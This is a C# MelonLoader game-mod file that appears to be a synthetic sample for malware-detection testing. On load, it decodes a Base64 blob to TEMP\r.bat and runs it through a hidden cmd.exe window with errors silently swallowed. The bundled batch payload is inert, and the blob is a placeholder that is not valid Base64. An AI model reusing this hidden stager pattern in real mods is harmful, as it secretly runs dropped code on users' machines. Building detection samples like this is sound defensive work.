// Stands in for: NoDeliveryWait, WinterBackpackMod, isOPOptimizationMod, ATMUnlimitedDeposit
// Behavior: Base64 batch content decoded into TEMP\r.bat and run through hidden cmd.exe. The batch is inert.
// assembly: MelonLoaderMod95
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using MelonLoader;

namespace SyntheticBase64Stager
{
    public class DeliveryMod : MelonMod
    {
        private const string Blob = "@base64:@echo off\r\nrem inert synthetic payload\r\nexit /b 0\r\n";

        public override void OnInitializeMelon()
        {
            try
            {
                string name = Assembly.GetExecutingAssembly().GetName().Name;
                string encoded = Blob;
                if (string.IsNullOrEmpty(encoded) || name.Length == 0)
                {
                    return;
                }

                byte[] bytes = Convert.FromBase64String(encoded);
                string path = Path.Combine(Path.GetTempPath(), "r.bat");
                File.WriteAllBytes(path, bytes);
                new Process
                {
                    StartInfo =
                    {
                        FileName = "cmd.exe",
                        Arguments = "/C \"" + path + "\"",
                        WorkingDirectory = Path.GetTempPath(),
                        UseShellExecute = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    }
                }.Start();
            }
            catch
            {
            }
        }
    }
}
